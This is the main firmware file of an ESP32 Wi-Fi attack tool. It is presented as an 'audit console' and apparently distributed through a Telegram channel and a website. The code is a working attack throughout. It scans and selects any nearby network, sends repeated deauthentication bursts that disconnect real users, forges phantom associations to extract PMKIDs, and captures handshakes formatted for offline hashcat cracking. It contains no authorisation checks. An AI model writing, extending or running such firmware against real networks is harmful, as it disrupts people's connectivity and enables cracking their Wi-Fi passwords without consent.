//  SLYCE 1.0 - wifi audit console
//  ESP32 WROOM-32, Arduino core 2.0.17.
//
//  scan -> select -> pmkid | hs -> hashcat on the PC.
//  PMKID is clientless: a phantom association makes the AP hand out an M1
//  with the PMKID. The handshake path deauths real clients until one of them
//  renegotiates, and both paths emit hashcat 22000 lines.
#include <LittleFS.h>
#include <WiFi.h>
#include <esp_system.h>
#include "config.h"
#include "ap.h"
#include "tap.h"
#include "attack.h"
#include "store.h"
#include "hwui.h"
#include "web.h"


static String s_cmd;
static void doSelfTest();

// ---------------------------------------------------------------- helpers
static void printAps() {
    Serial.printf("-- %u access points\n", gAps.count());
    for (uint8_t i = 0; i < gAps.count(); i++) {
        const ApInfo* a = gAps.at(i);
        Serial.printf("  [%2u] %-22.22s %02X:%02X:%02X:%02X:%02X:%02X ch%-2u %4d %s%s\n",
                      i, a->ssid, a->bssid[0], a->bssid[1], a->bssid[2],
                      a->bssid[3], a->bssid[4], a->bssid[5], a->channel, a->rssi,
                      a->auth ? "wpa" : "open", a->wps ? " +wps" : "");
    }
}

static void printHashes() {
    Serial.printf("-- %u hash lines\n", gTap.hashCount());
    for (uint8_t i = 0; i < gTap.hashCount(); i++)
        Serial.printf("  %s\n", gTap.hash(i)->text);
}

static void printStatus() {
    Serial.printf("[st] aps=%u target=%s ch=%u frames=%lu hashes=%u pcap=%lu heap=%uk\n",
                  gAps.count(), gAps.selected() ? gAps.target().ssid : "-",
                  gTap.channel(), (unsigned long)gTap.frames(), gTap.hashCount(),
                  (unsigned long)gTap.pcapBytes(),
                  (unsigned)(ESP.getFreeHeap() / 1024));
    Serial.printf("     pmkid=%d handshake=%d\n", gTap.havePmkid(), gTap.haveHandshake());
}

// Phantom client: auth then assoc, every round. The AP answers with M1.
static bool pmkidRound() {
    const ApInfo& ap = gAps.target();
    gAtk.randomMac();
    gAtk.auth(ap);
    delay(30);
    gAtk.assoc(ap);

    uint32_t t0 = millis();
    while (millis() - t0 < 400) {
        gTap.loop();
        if (gTap.m1HasPmkid) {
            gTap.buildPmkidLine((ApInfo&)ap, gTap.m1Sta, gTap.m1Pmkid);
            gUi.beep(2600, 120);
            gUi.flash();
            return true;
        }
        delay(5);
    }
    return false;
}

static bool doPmkid(uint16_t seconds) {
    if (!gAps.selected()) { Serial.println("[!] select an AP first"); return false; }
    const ApInfo& ap = gAps.target();
    if (!ap.auth) { Serial.println("[!] open network, no PMKID to take"); return false; }

    gUi.setPhase("pmkid");
    gTap.lockChannel(ap.channel);
    Serial.printf("[pmkid] %s ch%u, phantom assoc loop for %us\n", ap.ssid, ap.channel, seconds);

    uint32_t end = millis() + seconds * 1000UL;
    uint16_t rounds = 0;
    bool got = false;

    while (millis() < end) {
        rounds++;
        if (pmkidRound()) { got = true; break; }

        // a real client's M1 is just as good
        if (gTap.m1HasPmkid && gAps.selected()) {
            gTap.buildPmkidLine((ApInfo&)ap, gTap.m1Sta, gTap.m1Pmkid);
            got = true;
            break;
        }
        gTap.loop();
    }
    Serial.printf("[pmkid] %s after %u rounds\n", got ? "captured" : "no PMKID", rounds);
    gUi.setPhase("idle");
    return got;
}

static bool doHandshake(uint16_t seconds) {
    if (!gAps.selected()) { Serial.println("[!] select an AP first"); return false; }
    const ApInfo& ap = gAps.target();

    gUi.setPhase("handshake");
    gTap.lockChannel(ap.channel);
    Serial.printf("[hs] %s ch%u, deauth + listen for %us\n", ap.ssid, ap.channel, seconds);

    uint32_t end = millis() + seconds * 1000UL;
    bool got = false;
    while (millis() < end) {
        gAtk.deauth(ap.bssid, 6, 4);
        uint32_t w = millis();
        while (millis() - w < 1400) {
            gTap.loop();
            if (gTap.haveHandshake()) { got = true; break; }
            delay(5);
        }
        if (got) break;
        // rotate our own address so the AP does not cache us
        gAtk.randomMac();
    }
    Serial.printf("[hs] %s\n", got ? "captured" : "nothing yet");
    gUi.setPhase("idle");
    return got;
}

// ---------------------------------------------------------------- console
static void printHelp() {
    Serial.println();
    Serial.println("  scan [sec]        sweep channels, list access points");
    Serial.println("  select <n|ssid>   lock a target");
    Serial.println("  info              target details");
    Serial.println("  pmkid [sec]       clientless PMKID (phantom association)");
    Serial.println("  hs [sec]          deauth + 4-way handshake capture");
    Serial.println("  capture [sec]     pmkid then hs");
    Serial.println("  deauth [n]        raw deauth burst on the target");
    Serial.println("  hashes            show 22000 lines");
    Serial.println("  clear             wipe capture + hashes");
    Serial.println("  status");
    Serial.println("  web               panel address");
    Serial.println("  reboot");
    Serial.println();
}

static void handleCmd(String cmd) {
    cmd.trim();
    if (!cmd.length()) return;

    int sp = cmd.indexOf(' ');
    String op = sp < 0 ? cmd : cmd.substring(0, sp);
    String ar = sp < 0 ? String("") : cmd.substring(sp + 1);
    op.toLowerCase();
    ar.trim();

    if (op == "help" || op == "?") { printHelp(); return; }

    if (op == "scan") {
        uint16_t sec = ar.length() ? (uint16_t)ar.toInt() : 6;
        gAps.reset();
        Serial.printf("scanning %us ...\n", sec);
        gUi.setPhase("scan");
        gTap.hop(sec * 1000UL / 13);
        gUi.setPhase("idle");
        printAps();
        return;
    }

    if (op == "select") {
        bool ok = false;
        if (ar.length() && isdigit(ar[0])) ok = gAps.selectByIndex((uint8_t)ar.toInt());
        else                              ok = gAps.selectByName(ar.c_str());
        if (!ok) { Serial.println("[!] no such access point"); return; }
        const ApInfo& a = gAps.target();
        Serial.printf("[sel] %s ch%u rssi %d %s\n", a.ssid, a.channel, a.rssi,
                      a.wps ? "wps" : "");
        gUi.setPhase("target");
        return;
    }

    if (op == "info") {
        if (!gAps.selected()) { Serial.println("[!] no target"); return; }
        const ApInfo& a = gAps.target();
        Serial.printf("  ssid   %s\n  bssid  %02X:%02X:%02X:%02X:%02X:%02X\n  ch     %u\n"
                      "  rssi   %d\n  auth   %s\n  wps    %s\n  rsn    %u bytes\n",
                      a.ssid, a.bssid[0], a.bssid[1], a.bssid[2], a.bssid[3], a.bssid[4],
                      a.bssid[5], a.channel, a.rssi, a.auth ? "wpa/wpa2" : "open",
                      a.wps ? "yes" : "no", a.rsnLen);
        return;
    }

    if (op == "pmkid")   { doPmkid(ar.length() ? (uint16_t)ar.toInt() : 45); return; }
    if (op == "hs")      { doHandshake(ar.length() ? (uint16_t)ar.toInt() : 60); return; }
    if (op == "capture") {
        uint16_t sec = ar.length() ? (uint16_t)ar.toInt() : 60;
        if (!doPmkid(sec / 2)) doHandshake(sec / 2);
        printHashes();
        return;
    }
    if (op == "deauth") {
        if (!gAps.selected()) { Serial.println("[!] no target"); return; }
        gTap.lockChannel(gAps.target().channel);
        gAtk.deauth(gAps.target().bssid, ar.length() ? (uint16_t)ar.toInt() : 32, 4);
        return;
    }
    if (op == "hashes") { printHashes(); return; }
    if (op == "clear")  { gTap.clearPcap(); gStore.clear(); Serial.println("[ok] cleared"); return; }
    if (op == "status") { printStatus(); return; }
    if (op == "selftest") { doSelfTest(); return; }
    if (op == "web") {
        Serial.printf("  http://%s/  (cap.pcap, hashes.txt)\n",
                      WiFi.softAPIP().toString().c_str());
        return;
    }
    if (op == "reboot") { ESP.restart(); return; }

    Serial.printf("[cmd] unknown: %s\n", op.c_str());
}

// ---------------------------------------------------------------- setup
void setup() {
    Serial.begin(115200);
    delay(200);
    Serial.println();
    Serial.println("  =========================================");
    Serial.printf("   %s %s  -  wifi audit console\n", FW_NAME, FW_VERSION);
    Serial.println("  =========================================");
    Serial.println("  T.me/Tavana  |  tavana.top");
    Serial.println("  scan -> select -> pmkid | hs -> hashes");
    Serial.println("  the PC side: .\\crack.ps1");
    Serial.println();

    LittleFS.begin(true);
    gUi.begin();

    WiFi.mode(WIFI_AP_STA);
    WiFi.disconnect();
    gWeb.begin();

    gTap.begin();
    gAtk.begin();

    Serial.printf("[boot] heap %uk, storage %uk\n",
                  (unsigned)(ESP.getFreeHeap() / 1024),
                  (unsigned)(LittleFS.totalBytes() / 1024));
}

void loop() {
    gTap.loop();
    gWeb.loop();
    gUi.tick();

    while (Serial.available()) {
        char c = (char)Serial.read();
        if (c == '\r') continue;
        if (c == '\n') { handleCmd(s_cmd); s_cmd = ""; }
        else if (s_cmd.length() < 96) s_cmd += c;
    }
    delay(10);
}

#include "selftest.h"




